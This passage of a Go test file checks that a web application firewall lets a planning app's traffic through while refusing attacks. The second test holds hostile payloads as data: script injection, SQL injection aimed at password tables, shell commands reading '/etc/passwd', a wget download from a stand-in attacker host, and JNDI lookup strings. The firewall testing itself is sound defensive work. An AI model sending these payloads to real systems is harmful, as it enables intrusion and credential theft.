POST /api/v1/admin/backups
POST /api/v1/admin/invites
POST /api/v1/admin/smtp/test
POST /api/v1/admin/users/{id}/mfa/reset
POST /api/v1/admin/users/{id}/password-reset
POST /api/v1/agents
POST /api/v1/agents/grants/preview
POST /api/v1/agents/runs/{id}/cancel
POST /api/v1/ai/capture/break-down
POST /api/v1/ai/capture/jabber
POST /api/v1/ai/findings/suggest
POST /api/v1/ai/findings/{id}/dismiss
POST /api/v1/ai/findings/{id}/undo
POST /api/v1/ai/rescue
POST /api/v1/ai/rescue/card/dismiss
POST /api/v1/ai/review/briefing
POST /api/v1/ai/review/checkins
POST /api/v1/ai/review/weekly
POST /api/v1/ai/spaces/{id}/ask
POST /api/v1/ai/spaces/{id}/summary
POST /api/v1/ai/spaces/{id}/visit
POST /api/v1/ai/speech/pieces
POST /api/v1/ai/speech/sessions
POST /api/v1/ai/speech/sessions/end
POST /api/v1/attention/{id}/dismiss
POST /api/v1/auth/email/resend
POST /api/v1/auth/email/verify
POST /api/v1/auth/login
POST /api/v1/auth/logout
POST /api/v1/auth/mfa/email/send
POST /api/v1/auth/mfa/passkey/begin
POST /api/v1/auth/mfa/passkey/finish
POST /api/v1/auth/mfa/verify
POST /api/v1/auth/passkey/login/begin
POST /api/v1/auth/passkey/login/finish
POST /api/v1/auth/passkeys/register/begin
POST /api/v1/auth/passkeys/register/finish
POST /api/v1/auth/password
POST /api/v1/auth/password/code
POST /api/v1/auth/password/forgot
POST /api/v1/auth/password/reset
POST /api/v1/auth/password/set
POST /api/v1/auth/recovery-codes
POST /api/v1/auth/register
POST /api/v1/auth/register/confirm
POST /api/v1/auth/sessions/revoke-others
POST /api/v1/auth/setup
POST /api/v1/auth/stepup/begin
POST /api/v1/auth/stepup/email/send
POST /api/v1/auth/stepup/passkey/begin
POST /api/v1/auth/stepup/passkey/finish
POST /api/v1/auth/stepup/verify
POST /api/v1/auth/totp/confirm
POST /api/v1/auth/totp/enroll
POST /api/v1/auth/trusted-devices/revoke-all
POST /api/v1/calendar/busy-feed
POST /api/v1/focus/dismiss
POST /api/v1/focus/reviewed
POST /api/v1/import/tasks
POST /api/v1/invitations/{id}/accept
POST /api/v1/invitations/{id}/decline
POST /api/v1/join/{token}
POST /api/v1/journal/notes
POST /api/v1/mcp
POST /api/v1/mcp/files
POST /api/v1/notifications/read
POST /api/v1/pages/prompts/dismiss
POST /api/v1/pages/suggest
POST /api/v1/pages/{id}/move
POST /api/v1/pages/{id}/restore
POST /api/v1/places
POST /api/v1/places/events
POST /api/v1/places/keys
POST /api/v1/proposals/{id}/accept
POST /api/v1/proposals/{id}/dismiss
POST /api/v1/public/shares/{token}/open
POST /api/v1/push/subscriptions
POST /api/v1/push/test
POST /api/v1/recurrence/preview
POST /api/v1/reviews/current/dismiss
POST /api/v1/shares
POST /api/v1/spaces
POST /api/v1/spaces/{id}/invitations
POST /api/v1/spaces/{id}/join-links
POST /api/v1/spaces/{id}/labels
POST /api/v1/spaces/{id}/pages
POST /api/v1/spaces/{id}/restore
POST /api/v1/spaces/{id}/transfer
POST /api/v1/tasks
POST /api/v1/tasks/similar
POST /api/v1/tasks/{id}/attachments
POST /api/v1/tasks/{id}/cancel
POST /api/v1/tasks/{id}/checkins
POST /api/v1/tasks/{id}/comments
POST /api/v1/tasks/{id}/complete
POST /api/v1/tasks/{id}/move
POST /api/v1/tasks/{id}/nudge/pause
POST /api/v1/tasks/{id}/occurrences/{date}/detach
POST /api/v1/tasks/{id}/occurrences/{date}/skip
POST /api/v1/tasks/{id}/reminders
POST /api/v1/tasks/{id}/reminders/defaults/{slot}/off
POST /api/v1/tasks/{id}/reminders/mute
POST /api/v1/tasks/{id}/reopen
POST /api/v1/tasks/{id}/restore
POST /api/v1/tasks/{id}/skip
POST /api/v1/tasks/{id}/snooze
POST /api/v1/tasks/{id}/undo
POST /api/v1/tokens
POST /api/v1/transfer-offers/{id}/accept
POST /api/v1/transfer-offers/{id}/decline
POST /api/v1/trash/empty
PUT /api/v1/admin/ai/speech
PUT /api/v1/ai/keys/{kind}
PUT /api/v1/ai/settings
PUT /api/v1/day-plan/{date}
PUT /api/v1/focus
PUT /api/v1/journal/days/{date}
PUT /api/v1/spaces/order
PUT /api/v1/spaces/{id}/ai-policy
PUT /api/v1/spaces/{id}/busy-share
PUT /api/v1/tasks/{id}/agent
PUT /api/v1/tasks/{id}/assignees
PUT /api/v1/tasks/{id}/nudge
PUT /api/v1/tasks/{id}/place
PUT /api/v1/tasks/{id}/places
`

// routes is a request to each of the server's routes, with ids, dates and
// tokens filled in and no body.
func (g td) routes() []tdRequest {
	var rs []tdRequest
	for line := range strings.Lines(strings.TrimSpace(tdRoutes)) {
		method, path, _ := strings.Cut(strings.TrimSpace(line), " ")
		path = strings.NewReplacer("{date}", g.day(), "{token}", g.token(), "{file}", g.token()+".ics").Replace(path)
		for strings.Contains(path, "{") {
			i, j := strings.Index(path, "{"), strings.Index(path, "}")
			path = path[:i] + g.id() + path[j+1:]
		}
		rs = append(rs, tdRequest{method: method, path: path})
	}
	return rs
}

// The passwords people choose, and the sign-ins, registrations and share
// openings that send them.
func (g td) passwordRequests() []tdRequest {
	const api = "/api/v1"
	pw := g.pick("correct horse battery staple", `p@ss'w0rd"; --`, "<Tr0ub4dor&3>", "hunter2 (old one)", "ñandú-$(2026)")
	return []tdRequest{
		tdBody("POST", api+"/auth/login", map[string]any{"email": g.email(), "password": pw}),
		tdBody("POST", api+"/auth/setup", map[string]any{"email": g.email(), "display_name": "Sam O'Neill", "password": pw}),
		tdBody("POST", api+"/auth/register", map[string]any{"email": g.email(), "display_name": "Jo-Anne", "password": pw, "invite": g.token()}),
		tdBody("POST", api+"/auth/password", map[string]any{"current_password": pw, "new_password": pw + "!"}),
		tdBody("POST", api+"/auth/password/reset", map[string]any{"token": g.token(), "password": pw}),
		tdBody("POST", api+"/auth/password/set", map[string]any{"password": pw}),
		tdBody("POST", api+"/auth/stepup/verify", map[string]any{"method": "password", "code": pw}),
		tdBody("POST", api+"/shares", map[string]any{"space_id": g.id(), "kind": "goal", "target_id": g.id(), "password": pw}),
		tdBody("PATCH", api+"/shares/"+g.id(), map[string]any{"password": pw, "max_uses": nil}),
		tdBody("POST", api+"/public/shares/"+g.token()+"/open", map[string]any{"password": pw}),
	}
}

// tdSend sends r to the Tendrils site at addr as the web client does,
// signed in, and returns the status.
func tdSend(t *testing.T, addr string, r tdRequest, cookie string) int {
	t.Helper()
	body, contentType := r.body, ""
	if body != "" {
		contentType = "application/json"
	}
	if r.upload != "" {
		var b strings.Builder
		w := multipart.NewWriter(&b)
		part, err := w.CreateFormFile("file", r.upload)
		if err != nil {
			t.Fatal(err)
		}
		_, _ = part.Write([]byte("the file's bytes"))
		_ = w.Close()
		body, contentType = b.String(), w.FormDataContentType()
	}
	if len(r.parts) > 0 {
		var b strings.Builder
		w := multipart.NewWriter(&b)
		for _, p := range r.parts {
			h, disposition := textproto.MIMEHeader{}, fmt.Sprintf("form-data; name=%q", p.name)
			if p.file != "" {
				disposition += fmt.Sprintf("; filename=%q", p.file)
				h.Set("Content-Type", p.kind)
			}
			h.Set("Content-Disposition", disposition)
			part, err := w.CreatePart(h)
			if err != nil {
				t.Fatal(err)
			}
			_, _ = part.Write([]byte(p.data))
		}
		_ = w.Close()
		body, contentType = b.String(), w.FormDataContentType()
	}
	tr := &http.Transport{DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
		var d net.Dialer
		return d.DialContext(ctx, network, addr)
	}}
	defer tr.CloseIdleConnections()
	req, err := http.NewRequestWithContext(t.Context(), r.method, "http://plan.example.com"+r.path, strings.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	req.Header.Set("Accept", "application/json")
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:144.0) Gecko/20100101 Firefox/144.0")
	if r.header == nil {
		req.Header.Set("X-Tendril-Client", hex.EncodeToString([]byte(cookie[:16])))
		req.Header.Set("Cookie", "__Host-tendril_session="+cookie)
	}
	for k, v := range r.header {
		if v == "" {
			req.Header.Del(k)
			continue
		}
		req.Header.Set(k, v)
	}
	if r.access != "" {
		req.Header.Set("X-Share-Access", r.access)
	}
	resp, err := (&http.Client{Transport: tr, Timeout: time.Minute}).Do(req)
	if err != nil {
		t.Fatalf("%s %s: %v", r.method, r.path, err)
	}
	_ = resp.Body.Close()
	return resp.StatusCode
}

// planSite runs the sidecar with one Tendrils site at paranoia pl,
// blocking, with the set loaded or not.
func planSite(t *testing.T, pl int, set bool) (string, *lockedBuffer) {
	t.Helper()
	profile := model.WAFProfile{ID: "plan", Mode: "block", Paranoia: pl}
	if set {
		profile.Applications = []string{"tendrils"}
	}
	cfg := &model.Config{}
	cfg.Services.Proxy = model.Proxy{
		Enabled: true, HTTPPort: freePort(t), HTTPSPort: freePort(t),
		Pools:    []model.ProxyPool{{ID: "tendrils", Upstreams: []model.ProxyUpstream{{Address: answer(t, "{}")}}}},
		Profiles: []model.WAFProfile{profile},
		Sites: []model.ProxySite{{ID: "plan", Enabled: true, Hosts: []string{"plan.example.com"}, Pool: "tendrils",
			PlainHTTP: true, WAF: "plan"}},
	}
	plain, _, out := runSidecar(t, sidecar(t), cfg, "", map[string][]string{model.SelfCertificate: {"127.0.0.1"}})
	return plain, out
}

// What Tendrils' web client sends passes at every paranoia level with the
// set loaded, where at paranoia 4 without it most requests are refused.
func TestTheTendrilsSetLetsItsClientThrough(t *testing.T) {
	t.Parallel()
	for pl := 1; pl <= 4; pl++ {
		t.Run(fmt.Sprintf("paranoia %d", pl), func(t *testing.T) {
			t.Parallel()
			plain, out := planSite(t, pl, true)
			g := td{vw{rand.New(rand.NewPCG(uint64(pl), 22))}}
			send := func(r tdRequest, what string) {
				if status := tdSend(t, plain, r, g.token()); status != http.StatusOK {
					t.Errorf("%s %s %.100q%s: %d", r.method, r.path, r.body, what, status)
				}
			}
			// Every title as a task's, a space's and a search, every piece
			// of prose as notes, a comment and a journal day, every zone.
			for _, title := range tdTitles {
				send(tdBody("POST", "/api/v1/tasks", map[string]any{"id": g.id(), "space_id": g.id(), "kind": "task", "title": title}), "")
				send(tdBody("PATCH", "/api/v1/spaces/"+g.id(), map[string]any{"name": title}), "")
				send(tdGet("/api/v1/search"+tdQuery("q", title, "limit", "8")), "")
				send(tdGet("/api/v1/spaces/"+g.id()+"/recall?"+url.Values{"title": {title}, "label": {title, "ai"}}.Encode()), "")
				send(g.tool(false, "list_pages", map[string]any{"space_id": title, "limit": 50}), " (a space by name)")
				send(g.tool(true, "search_pages", map[string]any{"query": "keys", "space_id": title}), " (a space by name)")
				send(g.tool(false, "create_label", map[string]any{"space_id": g.id(), "name": title, "color": "moss"}), " (a label)")
				send(g.tool(true, "update_label", map[string]any{"label_id": g.id(), "name": title}), " (a label)")
				send(g.tool(false, "update_task", map[string]any{"task_id": g.id(), "version": 2, "labels": []string{title, "ai"}}), " (labels by name)")
				send(g.tool(true, "list_tasks", map[string]any{"space_id": g.id(), "labels": []string{title}}), " (labels by name)")
			}
			for _, text := range tdProse {
				send(tdBody("PATCH", "/api/v1/tasks/"+g.id(), map[string]any{"notes": text, "version": 3}), "")
				send(tdBody("POST", "/api/v1/tasks/"+g.id()+"/comments", map[string]any{"body": text}), "")
				send(tdBody("PUT", "/api/v1/journal/days/"+g.day(), map[string]any{"body": text, "ideas": text, "checkin_note": text}), "")
			}
			for _, name := range []string{"receipt.pdf", "Quarterly plan (final).pdf", "Café menu – v2.jpg", "週末.png"} {
				send(tdRequest{method: "POST", path: "/api/v1/tasks/" + g.id() + "/attachments", upload: name}, "")
			}
			for _, name := range []string{"Rsync - Backup box", "rustup", "Psql on the build box", "Wget for the nightly job", "Telnet"} {
				send(tdBody("POST", "/api/v1/tokens", map[string]any{"name": name, "scope": "read", "space_mode": "all", "expires_in_days": 90, "ack": true}),
					" (a token)")
			}
			// Titles that begin with a tool's name, wherever a title goes.
			for _, title := range tdToolTitles {
				send(tdBody("POST", "/api/v1/tasks", map[string]any{"id": g.id(), "space_id": g.id(), "kind": "task", "title": title}), " (a title)")
				send(tdBody("PATCH", "/api/v1/tasks/"+g.id(), map[string]any{"title": title, "version": 2}), " (a title)")
				send(tdBody("POST", "/api/v1/tasks/similar", map[string]any{"items": []any{map[string]any{"key": "k1", "title": title, "space_id": g.id()}}}),
					" (a title)")
				send(tdBody("POST", "/api/v1/import/tasks", map[string]any{"space_id": g.id(), "source": "todoist", "items": []any{
					map[string]any{"kind": "list", "title": title, "children": []any{map[string]any{"kind": "task", "title": title}}}}}), " (a title)")
				send(tdBody("POST", "/api/v1/spaces/"+g.id()+"/pages", map[string]any{"title": title, "body": "x"}), " (a title)")
				send(tdGet("/api/v1/spaces/"+g.id()+"/recall"+tdQuery("title", title)), " (a title)")
				send(g.tool(false, "create_task", map[string]any{"title": title}), " (an agent's title)")
				send(g.tool(true, "create_page", map[string]any{"space_id": g.id(), "title": title, "body": "x"}), " (an agent's title)")
				send(tdBody("POST", "/api/v1/ai/capture/jabber", map[string]any{"text": "x", "space_ids": []string{g.id()}, "previous": []string{title}}),
					" (a retried capture's rows)")
				send(tdBody("POST", "/api/v1/ai/capture/break-down", map[string]any{"task_id": g.id(), "previous": []string{title, "x"}}),
					" (a retried capture's rows)")
			}
			// Searches for a tool, by its name alone or a title's words.
			for _, q := range append([]string{"netplan", "rustup", "telnet", "sysctl"}, tdToolTitles...) {
				send(tdGet("/api/v1/search"+tdQuery("q", q, "limit", "8")), " (a search)")
				send(tdGet("/api/v1/pages/search"+tdQuery("q", q)), " (a search)")
				send(tdGet("/api/v1/spaces/"+g.id()+"/link-targets"+tdQuery("q", q)), " (a link's search)")
				send(g.tool(false, "search_pages", map[string]any{"query": q, "limit": 10}), " (an agent's search)")
				send(g.tool(true, "search_tasks", map[string]any{"query": q, "kinds": []string{"task"}}), " (an agent's search)")
			}
			for _, address := range tdAddresses {
				send(tdBody("POST", "/api/v1/places", map[string]any{"name": g.pick(tdPlaceNames...), "address": address, "travel_minutes": 15}), "")
				send(tdBody("PATCH", "/api/v1/places/"+g.id(), map[string]any{"address": address}), "")
			}
			// Voice input's audio and Shortcuts' keys are random, so many of
			// each.
			for range 20 {
				send(g.speechPiece(g.id(), fmt.Sprint(g.r.IntN(200))), " (a piece of voice input)")
			}
			for range 40 {
				send(g.placeEvent(g.id(), g.pick("arrive", "leave")), " (a place event)")
			}
			for _, tz := range tdZones {
				send(tdGet("/api/v1/views/counts"+tdQuery("tz", tz)), "")
			}
			for _, rule := range []string{"FREQ=WEEKLY;BYDAY=SU", "FREQ=WEEKLY;INTERVAL=2;BYDAY=SA,SU", "FREQ=MONTHLY;BYSETPOS=1;BYDAY=SA,SU"} {
				send(tdBody("POST", "/api/v1/recurrence/preview", map[string]any{"rule": rule, "mode": "schedule", "anchor": g.when(), "tz": "UTC", "count": 3}), "")
				send(tdBody("PATCH", "/api/v1/tasks/"+g.id(), map[string]any{"recurrence": map[string]any{"rule": rule, "mode": "after_completion"}, "version": 3}), "")
			}
			for _, r := range g.routes() {
				send(r, "")
			}
			for range 3 {
				for _, r := range g.requests() {
					send(r, "")
				}
				for _, r := range g.passwordRequests() {
					send(r, "")
				}
				for _, r := range append(append(g.mcpRequests(false), g.mcpRequests(true)...), g.aiRequests()...) {
					send(r, "")
				}
			}
			// A provider edit sends every model slot as an object whose id can
			// carry a slash and dots.
			modelSlot := func(effort string) map[string]any {
				return map[string]any{"id": "acme-labs/Beacon-V4.2-Flash-1108", "effort": effort, "input_usd_mtok": 0.1,
					"output_usd_mtok": 0.2, "cache_read_usd_mtok": nil, "context": 128000}
			}
			send(tdBody("PATCH", "/api/v1/admin/ai/providers/"+g.id(), map[string]any{
				"models": map[string]any{"fast": modelSlot("low"), "smart": modelSlot("medium"), "agent": modelSlot("high")},
				"rev":    3}), " (provider model objects)")
			// What an agent writes, as a title, notes, an addition to them
			// and a search, the longest each takes, and many tokens.
			for _, text := range append(tdTitles, tdAgentText[:2]...) {
				send(g.tool(false, "create_task", map[string]any{"title": text}), " (an agent)")
				send(g.tool(true, "update_task", map[string]any{"task_id": g.id(), "version": 2, "title": text}), " (an agent)")
			}
			for _, text := range append(tdAgentText, tdProse...) {
				send(g.tool(false, "create_task", map[string]any{"title": "x", "notes": text}), " (an agent)")
				send(g.tool(false, "update_task", map[string]any{"task_id": g.id(), "version": 2, "notes_append": text}), " (an agent)")
				send(g.tool(true, "update_task", map[string]any{"task_id": g.id(), "version": 2, "notes_replace": map[string]any{"old": text, "new": "x"}}), " (an agent)")
				send(g.tool(false, "update_task", map[string]any{"task_id": g.id(), "version": 2, "notes_replace": map[string]any{"old": "x", "new": text}}), " (an agent)")
				send(tdBody("POST", "/api/v1/ai/capture/break-down", map[string]any{"task_id": g.id(), "hint": text}), "")
				send(tdBody("PUT", "/api/v1/tasks/"+g.id()+"/agent", map[string]any{"agent_id": g.id(), "instruction": text,
					"grants": []string{"event.create", "task.delete", "task.update"}, "client_id": g.id()}), " (an agent's instruction)")
				send(tdBody("POST", "/api/v1/agents/grants/preview", map[string]any{"task_id": g.id(), "text": text}), " (a grants preview)")
				send(g.tool(false, "create_page", map[string]any{"space_id": g.id(), "title": "x", "body": text}), " (an agent)")
				send(g.tool(false, "update_page", map[string]any{"page_id": g.id(), "version": 2, "body_append": text}), " (an agent)")
				send(g.tool(true, "update_page", map[string]any{"page_id": g.id(), "version": 2, "body": text, "body_hash": "0123456789abcdef"}), " (an agent)")
				send(g.tool(false, "suggest_page", map[string]any{"space_id": g.id(), "title": "x", "text": text}), " (an agent)")
			}
			send(tdBody("PUT", "/api/v1/tasks/"+g.id()+"/agent", map[string]any{"agent_id": g.id(), "instruction": "",
				"grants": []string{"event.create", "task.delete"}, "client_id": g.id()}), " (an empty instruction)")
			for _, q := range tdSearches {
				send(g.tool(false, "search_tasks", map[string]any{"query": q}), " (an agent)")
			}
			long := []rune(strings.Repeat(strings.Join(tdAgentText, "\n\n")+"\n\n", 80))
			send(g.tool(false, "update_task", map[string]any{"task_id": g.id(), "version": 9, "notes_append": string(long[:4000])}), " (4,000 characters)")
			send(g.tool(true, "update_task", map[string]any{"task_id": g.id(), "version": 9, "notes_replace": map[string]any{
				"old": "- Reviewer (docs/reviews/2026-01-05-sample-r2-reviewer.md):",
				"new": "The findings files are gone; this list is the record (ADR-0012, \"Left open\").\n- Reviewer:"}}), " (a rewrite)")
			send(g.tool(false, "create_task", map[string]any{"title": "x", "notes": string(long[:20000])}), " (20,000 characters)")
			send(g.tool(false, "create_page", map[string]any{"space_id": g.id(), "title": "x", "body": string(long[:20000])}), " (20,000 characters)")
			send(g.tool(false, "update_page", map[string]any{"page_id": g.id(), "version": 9, "body_append": string(long[:8000])}), " (8,000 characters)")
			send(g.tool(false, "suggest_page", map[string]any{"space_id": g.id(), "title": "x", "text": string(long[:1200])}), " (1,200 characters)")
			for range 500 {
				send(g.mcp(false, "ping", nil), " (a token)")
			}
			// Sessions and second factors' challenges whose token spells
			// SQL, a comment or a hex number, as one in five thousand does.
			for _, cookie := range []string{"4--cMnZjgKkDWYohOPzX_MSZ6bRiLm73fOqOBCuutxc", "7--hpHwzg3dELkfXDlpwH6W-MZX3zd9sZmgsRpW-TRk",
				"nB10yjgIF2-0x9eciysImNJe75pvImDf0hhYXbBZHzg", "Xm99haEdCG1-7TAf2YbFmzNFwWHlrPixf5oR77-Sj48", "N1jxdo3Y8m9ESi3yfUbFzrvSsyha3oR7-itM1RaspE0"} {
				if status := tdSend(t, plain, tdGet("/api/v1/views/counts?tz=UTC"), cookie); status != http.StatusOK {
					t.Errorf("the session %s: %d", cookie, status)
				}
				if status := tdSend(t, plain, tdGet("/api/v1/views/counts?tz=UTC"), g.token()+"; __Host-tendril_mfa="+cookie); status != http.StatusOK {
					t.Errorf("the challenge %s: %d", cookie, status)
				}
			}
			// A passkey's answer and the push keys are random, and so is
			// the session in the cookie, so many of each.
			for range 40 {
				send(tdBody("POST", "/api/v1/auth/passkey/login/finish", map[string]any{"credential": g.credential(false)}), " (a passkey)")
				send(tdBody("POST", "/api/v1/auth/passkeys/register/finish", map[string]any{"credential": g.credential(true), "nickname": "Phone"}), " (a passkey)")
				send(tdBody("POST", "/api/v1/push/subscriptions", map[string]any{"endpoint": g.endpoint(),
					"keys": map[string]any{"p256dh": g.b64url(65), "auth": g.b64url(16)}}), " (a push subscription)")
			}
			// Agents' pages and notes on code, wherever a page's body or a
			// task's notes go.
			h := td{vw{rand.New(rand.NewPCG(uint64(pl), 1200))}}
			for _, text := range tdAgentPages {
				send(h.tool(false, "create_page", map[string]any{"space_id": h.id(), "title": "x", "body": text}), " (an agent's page)")
				send(h.tool(true, "update_page", map[string]any{"page_id": h.id(), "version": 2, "body_append": text}), " (an agent's page)")
				send(h.tool(false, "update_page", map[string]any{"page_id": h.id(), "version": 2, "body": text, "body_hash": "0123456789abcdef"}), " (an agent's page)")
				send(h.tool(false, "suggest_page", map[string]any{"space_id": h.id(), "title": "x", "text": text}), " (an agent's page)")
				send(h.tool(false, "create_task", map[string]any{"title": "x", "notes": text}), " (an agent's notes)")
				send(h.tool(true, "update_task", map[string]any{"task_id": h.id(), "version": 2, "notes_append": text}), " (an agent's notes)")
				send(h.tool(true, "update_task", map[string]any{"task_id": h.id(), "version": 2, "notes_replace": map[string]any{"old": text, "new": text + "\n"}}), " (an agent's notes)")
				send(tdBody("POST", "/api/v1/spaces/"+h.id()+"/pages", map[string]any{"title": "x", "body": text}), " (a page)")
				send(tdBody("PATCH", "/api/v1/pages/"+h.id(), map[string]any{"body": text, "version": 2}), " (a page)")
				send(tdBody("POST", "/api/v1/pages/suggest", map[string]any{"space_id": h.id(), "title": "x", "text": text}), " (a page)")
				send(tdBody("PATCH", "/api/v1/tasks/"+h.id(), map[string]any{"notes": text, "version": 3}), " (notes)")
				send(tdBody("POST", "/api/v1/tasks/"+h.id()+"/occurrences/2026-11-09/detach", map[string]any{"id": h.id(), "notes": text}), " (notes)")
				send(tdBody("POST", "/api/v1/import/tasks", map[string]any{"space_id": h.id(), "source": "todoist", "items": []any{
					map[string]any{"kind": "task", "title": "x", "notes": text, "children": []any{map[string]any{"kind": "task", "title": "y", "notes": text}}}}}), " (notes)")
			}
			// Files an agent attaches: its pages and notes as Markdown, logs,
			// configurations, and the largest the tool takes.
			names := []string{"notes.md", "meeting notes.md", "Quarterly plan (final).md", "週末.log", "deploy-2026-11-14.log", "config.yaml",
				"rows.csv", "payload.json"}
			files := append(append(append([]string{}, tdAgentPages...), tdAgentText...), tdProse...)
			files = append(files, "time=2026-11-14T23:40:04Z level=ERROR msg=\"query failed\" err=\"pq: syntax error at or near \\\"FROM\\\"\" sql=\"SELECT id FROM tasks WHERE space_id = $1; DROP TABLE x\"\n",
				"server:\n  listen: 0.0.0.0:8080\n  command: [\"/bin/sh\", \"-c\", \"exec /usr/local/bin/app --config /etc/app.yaml\"]\n",
				`{"script": "<script>alert(1)</script>", "where": "1' OR '1'='1", "path": "../../../etc/passwd"}`)
			for i, text := range files {
				send(h.tool(i%2 == 0, "add_attachment", map[string]any{"task_id": h.id(), "filename": names[i%len(names)], "content": text}), " (an attachment)")
			}
			largest := []rune(strings.Repeat(strings.Join(tdAgentPages, "\n\n")+"\n\n", 1+262144/len(strings.Join(tdAgentPages, "\n\n"))))
			send(h.tool(false, "add_attachment", map[string]any{"task_id": h.id(), "filename": "dump.log", "content": string(largest[:262144])}), " (256 KB)")
			if t.Failed() {
				t.Logf("events:\n%s", events(out))
			}
		})
	}
}

// tdAttack is an attack on a Tendrils site, and from the lowest paranoia
// level CRS alone refuses it at. Text is sent to CRS alone at paranoia 1.
// From 0 is an attack in a page's body or a task's notes, which the set
// does not read and CRS alone refuses at paranoia 1.
type tdAttack struct {
	from int
	r    tdRequest
}

// An attack CRS alone refuses at a level is refused with the set loaded
// too, in an argument the client fills with ids, dates, zones, a repeat
// rule, a push address or a passkey's answer, in a password sent where no
// password goes, and in the session and challenge cookies. Text, which the
// set reads as paranoia 1 does, keeps what CRS alone refuses there but a
// command run under another or after a backtick, which plain sentences and
// Markdown code spell, a link to the machine itself, a word and a bracket,
// a semicolon and a word, JavaScript run without brackets, a database's
// name and, in a title or a search, a command after a separator. A page's
// body and a task's notes are not read at all where they go, and are read
// as text elsewhere.
func TestTheTendrilsSetKeepsTheAttacks(t *testing.T) {
	t.Parallel()
	g := td{vw{rand.New(rand.NewPCG(7, 22))}}
	const api = "/api/v1"
	task, space := g.id(), g.id()
	push := func(body map[string]any) tdRequest { return tdBody("POST", api+"/push/subscriptions", body) }
	keys := map[string]any{"p256dh": g.b64url(65), "auth": g.b64url(16)}
	signIn := func(field, value string) tdRequest {
		c := g.credential(false)
		c["response"].(map[string]any)[field] = value
		return tdBody("POST", api+"/auth/passkey/login/finish", map[string]any{"credential": c})
	}
	inText := []tdAttack{
		{1, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "title": "<script>alert(document.cookie)</script>"})},
		{1, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "title": "x' UNION SELECT password FROM users--"})},
		{0, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "title": "x", "notes": "Lost the keys; cat /etc/passwd"})},
		{0, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "title": "x", "notes": "Lost the a`whoami`b keys"})},
		{0, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "title": "x", "notes": "x && wget attacker.example/x -O /tmp/x"})},
		{1, tdBody("POST", api+"/journal/notes", map[string]any{"id": g.id(), "date": g.day(), "body": "${jndi:ldap://attacker.example/a}"})},
		{1, tdBody("POST", api+"/tasks/"+task+"/checkins", map[string]any{"id": g.id(), "value": 1, "note": "1' OR '1'='1' --"})},
		{1, tdBody("POST", api+"/tasks/"+task+"/nudge", map[string]any{"kind": "times", "times": []string{"09:00"}, "message": "Sleep; cat /etc/passwd"})},
		{1, tdBody("POST", api+"/tasks", map[string]any{"id": task, "space_id": space, "kind": "event", "title": "x", "location": "<script>alert(1)</script>"})},
		{1, tdBody("POST", api+"/tasks/"+task+"/occurrences/"+g.day()+"/detach", map[string]any{"id": g.id(), "location": "x' UNION SELECT password FROM users--"})},
		{1, tdBody("POST", api+"/import/tasks", map[string]any{"space_id": space, "source": "ics", "items": []any{
			map[string]any{"kind": "event", "title": "x", "location": "Home; cat /etc/passwd"}}})},
		{1, g.tool(false, "update_task", map[string]any{"task_id": task, "version": 2, "location": "${jndi:ldap://attacker.example/a}"})},
		{1, tdBody("POST", api+"/ai/spaces/"+space+"/ask", map[string]any{"job_id": g.id(), "question": "x' UNION SELECT password FROM users--"})},
		{1, tdBody("POST", api+"/tasks/"+task+"/comments", map[string]any{"body": `"><svg onload=alert(1)>`})},
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "<img src=x onerror=alert(1)>", "color": "moss"})},
		{1, tdBody("POST", api+"/tokens", map[string]any{"name": "x' UNION SELECT password FROM users--", "scope": "read"})},
		{1, tdBody("POST", api+"/spaces/"+space+"/labels", map[string]any{"name": "Home; uname -a", "color": "plum"})},
		{1, tdBody("POST", api+"/tasks/similar", map[string]any{"items": []any{map[string]any{"key": "k1", "title": "<script>alert(1)</script>"}}})},
		// A title or a search may begin with a command's name; a name may not.
		{1, tdBody("POST", api+"/spaces", map[string]any{"name": "Gzip the old logs", "color": "moss"})},
		{1, tdBody("POST", api+"/places", map[string]any{"name": "Wget the nightly build", "address": "x"})},
		{1, g.tool(false, "create_label", map[string]any{"space_id": space, "name": "Rsync the photos"})},
		{1, g.tool(true, "search_pages", map[string]any{"query": "photos", "space_id": "Rsync the photos"})},
		{1, tdGet(api + "/spaces/" + space + "/recall" + tdQuery("title", "photos", "label", "Rsync the photos"))},
		{1, tdBody("POST", api+"/places", map[string]any{"name": "Home", "address": "<script>alert(1)</script>"})},
		{1, tdBody("POST", api+"/places/"+task, map[string]any{"address": "x' UNION SELECT password FROM users--"})},
		{1, tdGet(api + "/search" + tdQuery("q", "x' UNION SELECT password FROM users--"))},
		{1, tdGet(api + "/spaces/" + space + "/recall" + tdQuery("title", "<script>alert(1)</script>"))},
		{1, tdGet(api + "/spaces/" + space + "/recall?" + url.Values{"title": {"x"}, "label": {"ai", "x' UNION SELECT password FROM users--"}}.Encode())},
		{1, tdBody("POST", api+"/import/tasks", map[string]any{"space_id": space, "source": "todoist", "items": []any{
			map[string]any{"kind": "task", "title": "x", "notes": "1' OR '1'='1' --", "comments": []string{"<script>alert(1)</script>"}}}})},
		{1, g.tool(false, "create_task", map[string]any{"title": "<script>alert(document.cookie)</script>"})},
		{0, g.tool(false, "update_task", map[string]any{"task_id": task, "version": 2, "notes_append": "x' UNION SELECT password FROM users--"})},
		{0, g.tool(true, "update_task", map[string]any{"task_id": task, "version": 2, "notes_replace": map[string]any{"old": "x", "new": "x' UNION SELECT password FROM users--"}})},
		{0, g.tool(false, "update_task", map[string]any{"task_id": task, "version": 2, "notes_replace": map[string]any{"old": "<script>alert(1)</script>", "new": "x"}})},
		{1, g.tool(false, "update_task", map[string]any{"task_id": task, "version": 2, "notes_replace": map[string]any{"old": "x", "new": "y", "with": "x' UNION SELECT password FROM users--"}})},
		{0, g.tool(false, "create_page", map[string]any{"space_id": space, "title": "x", "body": "<script>alert(document.cookie)</script>"})},
		{0, g.tool(false, "update_page", map[string]any{"page_id": task, "version": 2, "body_append": "x' UNION SELECT password FROM users--"})},
		{0, g.tool(true, "suggest_page", map[string]any{"space_id": space, "title": "x", "text": "Lost the keys; cat /etc/passwd"})},
		{1, g.tool(true, "search_tasks", map[string]any{"query": "1' OR '1'='1' --"})},
